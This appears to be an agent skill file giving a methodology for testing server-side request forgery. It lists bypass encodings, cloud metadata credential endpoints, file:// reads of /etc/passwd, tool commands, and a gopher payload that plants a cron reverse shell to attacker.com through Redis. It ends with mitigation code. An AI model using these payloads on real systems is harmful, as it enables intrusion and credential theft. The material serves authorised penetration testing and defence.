---
name: ssrf-testing
description: Professional skills and methodology for SSRF Server-Side Request Forgery testing
version: 1.0.0
---

# SSRF Server-Side Request Forgery Testing

## Overview

SSRF (Server-Side Request Forgery) is a vulnerability that exploits server-initiated requests to access internal network resources, perform port scanning, or bypass firewalls. This skill set provides methods for detecting, exploiting, and mitigating SSRF vulnerabilities.

## Vulnerability Principle

Applications accept URL parameters and request the specified URL; attackers can control the target of the request, leading to:
- Access to internal network resources
- Local file reading
- Port scanning
- Bypassing firewalls
- Access to cloud service metadata

## Testing Methods

### 1. Identify SSRF Input Points

**Common Functions:**
- URL preview/screenshot
- File upload (remote URLs)
- Webhook callbacks
- API proxies
- Data import
- Image processing
- PDF generation

### 2. Basic Detection

**Test Local Loopback:**
```
http://127.0.0.1
http://localhost
http://0.0.0.0
http://[::1]
```

**Test Internal Network IPs:**
```
http://192.168.1.1
http://10.0.0.1
http://172.16.0.1
```

**Test File Protocols:**
```
file:///etc/passwd
file:///C:/Windows/System32/drivers/etc/hosts
```

### 3. Bypass Techniques

**IP Address Encoding:**
```
127.0.0.1 → 2130706433 (Decimal)
127.0.0.1 → 0x7f000001 (Hexadecimal)
127.0.0.1 → 0177.0.0.1 (Octal)
```

**Domain Resolution Bypass:**
```
127.0.0.1.xip.io
127.0.0.1.nip.io
localtest.me
```

**URL Redirection:**
```
http://attacker.com/redirect → http://127.0.0.1
```

**Protocol Confusion:**
```
http://127.0.0.1:80@evil.com
http://evil.com#@127.0.0.1
```

## Exploitation Techniques

### Internal Network Reconnaissance

**Port Scanning:**
```bash
# Using Burp Intruder
http://127.0.0.1:22
http://127.0.0.1:3306
http://127.0.0.1:6379
http://127.0.0.1:8080
http://127.0.0.1:9200
```

**Identify Services:**
- Response time differences
- Error messages
- HTTP status codes
- Response content

### Cloud Service Metadata

**AWS EC2:**
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**Google Cloud:**
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/
```

**Azure:**
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01
```

**Alibaba Cloud:**
```
http://100.100.100.200/latest/meta-data/
http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

### Internal Network Application Attacks

**Access Admin Backends:**
```
http://127.0.0.1:8080/admin
http://192.168.1.100/phpmyadmin
```

**Redis Unauthorized Access:**
```
http://127.0.0.1:6379
# Then send Redis commands
```

**FastCGI Attacks:**
```
http://127.0.0.1:9000
# Exploit FastCGI protocol to execute commands
```

## Advanced Exploitation

### Gopher Protocol

**Send Arbitrary Protocol Data:**
```
gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aquit%0d%0a
```

**Redis Command Execution:**
```
gopher://127.0.0.1:6379/_*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$57%0d%0a%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/attacker.com/4444 0>&1%0a%0a%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0asave%0d%0aquit%0d%0a
```

### Dict Protocol

**Port Scanning and Information Gathering:**
```
dict://127.0.0.1:6379/info
dict://127.0.0.1:3306/status
```

### File Protocol

**Read Local Files:**
```
file:///etc/passwd
file:///C:/Windows/System32/drivers/etc/hosts
file:///proc/self/environ
```

## Tool Usage

### SSRFmap

```bash
# Basic scanning
python3 ssrfmap.py -r request.txt -p url

# Port scanning
python3 ssrfmap.py -r request.txt -p url -m portscan

# Cloud metadata
python3 ssrfmap.py -r request.txt -p url -m cloud
```

### Gopherus

```bash
# Generate Gopher payload
python gopherus.py --exploit redis
```

### Burp Collaborator

**Detect Blind SSRF:**
```
http://burpcollaborator.net
# Observe for DNS/HTTP requests
```

## Verification and Reporting

### Verification Steps

1. Confirm control over the request target
2. Verify access to internal network resources or port scanning capabilities
3. Assess impact scope (internal network penetration, data leakage, etc.)
4. Record complete Proof of Concept (POC)

### Reporting Key Points

- Vulnerability location and input parameters
- Accessible internal network resources or ports
- Complete exploitation steps and POC
- Remediation suggestions (URL whitelisting, disabling dangerous protocols, etc.)

## Mitigation Measures

### Recommended Solutions

1. **URL Whitelisting**
   ```python
   ALLOWED_DOMAINS = ['example.com', 'cdn.example.com']
   parsed = urlparse(url)
   if parsed.netloc not in ALLOWED_DOMAINS:
       raise ValueError("Domain not allowed")
   ```

2. **Disable Dangerous Protocols**
   - Allow only http/https
   - Prohibit file://, gopher://, dict://, etc.

3. **IP Address Filtering**
   ```python
   import ipaddress
   
   def is_internal_ip(ip):
       return ipaddress.ip_address(ip).is_private or \
              ipaddress.ip_address(ip).is_loopback
   ```

4. **Use DNS Resolution Verification**
   - Resolve domain names to obtain IP addresses
   - Verify if the IP falls within the internal network range

5. **Network Isolation**
   - Restrict server outbound permissions
   - Use proxy servers

## Precautions

- Conduct testing only in authorized environments
- Avoid impacting internal network systems
- Note support for different protocols
- Monitor request frequency during testing to avoid triggering protection mechanisms
